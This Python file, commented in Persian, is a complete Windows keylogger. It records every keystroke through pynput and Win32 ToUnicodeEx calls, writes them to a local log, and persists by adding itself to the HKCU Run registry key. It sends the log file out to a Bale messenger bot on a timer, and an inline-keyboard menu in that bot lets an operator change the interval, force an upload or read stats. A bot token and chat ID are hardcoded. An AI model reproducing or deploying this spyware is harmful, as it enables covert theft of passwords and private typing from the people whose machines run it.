import os, sys, time, json, ctypes, threading, logging
from pynput import keyboard
import requests, winreg as reg

# --- تنظیمات مستقیم ---
BALE_TOKEN = "2054720348:eVeGp22NWXeRpGmnMXh7t-P0YoD1UqiTGhw"  # <-- توکن ربات بله
CHAT_ID = "667857389"       # <-- شناسه چت یا کانال

LOG_FILE = "keylog.txt"
STATS_FILE = "stats.json"
FLAG_FILE = "boot_flag.tmp"
APP_NAME = "MonarchKeyLogger"       # نامی که در Task Manager و Startup دیده می‌شود

logging.basicConfig(filename='error.log', level=logging.ERROR)
user32 = ctypes.windll.user32

class SecureKeyLogger:
    def __init__(self):
        self.current_log = ""
        self.lock = threading.Lock()
        self.listener = None
        self.send_interval = 30  # پیش‌فرض ۱ ساعت
        self.last_command_time = 0
        
        # بررسی توکن
        if BALE_TOKEN == "YOUR_BOT_TOKEN_HERE" or CHAT_ID == "YOUR_CHAT_ID_HERE":
            print("❌ خطا: لطفاً توکن و Chat ID را در ابتدای کد وارد کنید.")
            input("Press Enter to exit...")
            sys.exit(1)

        # اضافه کردن به Startup
        self.add_to_startup()

        self.stats = self.load_stats()
        self.check_system_reboot()
        self.update_stats("boots")

    # ================== مدیریت Startup ==================
    def add_to_startup(self):
        """اضافه کردن برنامه به لیست اجرای خودکار ویندوز"""
        try:
            # پیدا کردن مسیر دقیق فایل در حال اجرا
            exe_path = os.path.abspath(sys.argv[0])
            
            # اگر با پایتون اجرا شده، بهتر است مسیر مفسر + اسکریپت باشد
            # اما برای .exe فقط sys.argv[0] کافیست.
            # اینجا فرض بر این است که کاربر فایل .py را اجرا می‌کند یا بعداً exe می‌سازد.
            # برای اطمینان در حالت py:
            if exe_path.endswith('.py'):
                exe_path = f'"{sys.executable}" "{exe_path}"'
            
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            
            # باز کردن کلید رجیستری
            key = reg.OpenKey(reg.HKEY_CURRENT_USER, key_path, 0, reg.KEY_ALL_ACCESS)
            
            try:
                # چک کردن اینکه آیا قبلاً اضافه شده؟
                reg.QueryValueEx(key, APP_NAME)
                #print("✅ برنامه قبلاً در Startup ثبت شده است.")
            except FileNotFoundError:
                # اگر نبود، اضافه کن
                reg.SetValueEx(key, APP_NAME, 0, reg.REG_SZ, exe_path)
                print(f"✅ برنامه با موفقیت به Startup اضافه شد: {APP_NAME}")
            
            reg.CloseKey(key)
        except Exception as e:
            logging.error(f"Startup Error: {e}")
            print(f"⚠️ خطا در اضافه کردن به Startup: {e}")

    # ================== شنود کیبورد (تضمینی فارسی) ==================
    def get_char_from_key_press(self, key):
        try:
            hWnd = user32.GetForegroundWindow()
            hkl = user32.GetKeyboardLayout(user32.GetWindowThreadProcessId(hWnd, 0))
            vk = key.vk if hasattr(key, 'vk') else key.value.vk
            scan_code = user32.MapVirtualKeyExW(vk, 0, hkl)
            
            buf = ctypes.create_unicode_buffer(8)
            state = (ctypes.c_byte * 256)()
            user32.GetKeyboardState(ctypes.byref(state))
            
            result = user32.ToUnicodeEx(vk, scan_code, ctypes.byref(state), buf, 8, 0, hkl)
            return buf.value if result > 0 else ''
        except Exception as e:
            logging.error(f"ToUnicodeEx Error: {e}")
            return ''

    def on_press(self, key):
        try:
            if isinstance(key, keyboard.KeyCode):
                char = self.get_char_from_key_press(key)
                if char: self.add_to_log(char)
            elif key == keyboard.Key.space: self.add_to_log(' ')
            elif key == keyboard.Key.enter: self.add_to_log('\n')
            elif key == keyboard.Key.tab: self.add_to_log('\t')
            elif key == keyboard.Key.backspace:
                with self.lock:
                    if self.current_log: self.current_log = self.current_log[:-1]
        except: pass

    def add_to_log(self, text):
        with self.lock:
            self.current_log += text
            with open(LOG_FILE, 'a', encoding='utf-8') as f: f.write(text)

    # ================== ارتباط با بله ==================
    def bale_request(self, method, data=None, files=None):
        url = f"https://tapi.bale.ai/bot{BALE_TOKEN}/{method}"
        try:
            resp = requests.post(url, json=data, files=files, timeout=10)
            return resp.json() if resp.status_code == 200 else None
        except: return None

    def send_keyboard_menu(self):
        menu = {
            "inline_keyboard": [
                [{"text": "⏱ ۱ ساعت", "callback_data": "time_3600"}, 
                 {"text": "⏱ ۶ ساعت", "callback_data": "time_21600"},
                 {"text": "⏱ ۱۲ ساعت", "callback_data": "time_43200"}],
                [{"text": "📤 ارسال فوری", "callback_data": "flush_now"},
                 {"text": "ℹ️ وضعیت سیستم", "callback_data": "sys_info"}]
            ]
        }
        self.bale_request("sendMessage", {
            "chat_id": CHAT_ID,
            "text": "🛡️ پنل مدیریت KeyLogger\nگزینه مورد نظر را انتخاب کنید:",
            "reply_markup": json.dumps(menu)
        })

    def handle_callback(self, callback_query):
        now = time.time()
        if now - self.last_command_time < 5:
            self.bale_request("answerCallbackQuery", {"callback_query_id": callback_query["id"], "text": "⏳ صبر کنید..."})
            return
        self.last_command_time = now
        
        data = callback_query["data"]
        cid = callback_query["id"]
        
        if data.startswith("time_"):
            self.send_interval = int(data.split("_")[1])
            self.bale_request("answerCallbackQuery", {"callback_query_id": cid, "text": f"✅ تایمر: {self.send_interval//3600} ساعت"})
        elif data == "flush_now":
            self.send_log(force=True)
            self.bale_request("answerCallbackQuery", {"callback_query_id": cid, "text": "📤 ارسال شد"})
        elif data == "sys_info":
            info = f"🖥️ System Info:\nBoots: {self.stats['boots']}\nRestarts: {self.stats['restarts']}\nLogs Sent: {self.stats['logs_sent']}"
            self.bale_request("sendMessage", {"chat_id": CHAT_ID, "text": info})
            self.bale_request("answerCallbackQuery", {"callback_query_id": cid})

    def send_log(self, force=False):
        if not os.path.exists(LOG_FILE) or os.stat(LOG_FILE).st_size == 0: return
        try:
            with open(LOG_FILE, 'rb') as f:
                resp = requests.post(
                    f"https://tapi.bale.ai/bot{BALE_TOKEN}/sendDocument",
                    files={'document': f}, 
                    data={'chat_id': CHAT_ID}, 
                    timeout=10
                )
                if resp.status_code == 200:
                    with self.lock: self.current_log = ""
                    os.remove(LOG_FILE)
                    self.update_stats("logs_sent")
        except: pass

    # ================== آمار و سیستم ==================
    def load_stats(self):
        if os.path.exists(STATS_FILE):
            try:
                with open(STATS_FILE, 'r') as f: return json.load(f)
            except: pass
        return {"boots": 0, "restarts": 0, "logs_sent": 0}

    def save_stats(self):
        with open(STATS_FILE, 'w') as f: json.dump(self.stats, f)

    def update_stats(self, key_type):
        if key_type == "boots": self.stats["boots"] += 1
        elif key_type == "restarts": self.stats["restarts"] += 1
        elif key_type == "logs_sent": self.stats["logs_sent"] += 1
        self.save_stats()

    def check_system_reboot(self):
        if not os.path.exists(FLAG_FILE):
            with open(FLAG_FILE, "w") as f: f.write("boot")
        else:
            with open(FLAG_FILE, "w") as f: f.write("restarted")
            self.update_stats("restarts")

    # ================== حلقه اصلی ==================
    def start_scheduler(self):
        while True:
            time.sleep(self.send_interval)
            self.send_log()

    def start_poller(self):
        offset = 0
        while True:
            try:
                updates = self.bale_request("getUpdates", {"offset": offset, "timeout": 30})
                if updates and "result" in updates:
                    for u in updates["result"]:
                        offset = u["update_id"] + 1
                        if "callback_query" in u:
                            self.handle_callback(u["callback_query"])
            except: time.sleep(5)

    def start(self):
        threading.Thread(target=self.start_poller, daemon=True).start()
        threading.Thread(target=self.start_scheduler, daemon=True).start()
        
        # ارسال منو پس از ۳ ثانیه
        threading.Timer(3, self.send_keyboard_menu).start()
        
        with keyboard.Listener(on_press=self.on_press) as listener:
            self.listener = listener
            listener.join()

if __name__ == "__main__":
    print("🔐 Secure KeyLogger Started...")
    logger = SecureKeyLogger()
    try:
        logger.start()
    except KeyboardInterrupt:
        print("Stopped.")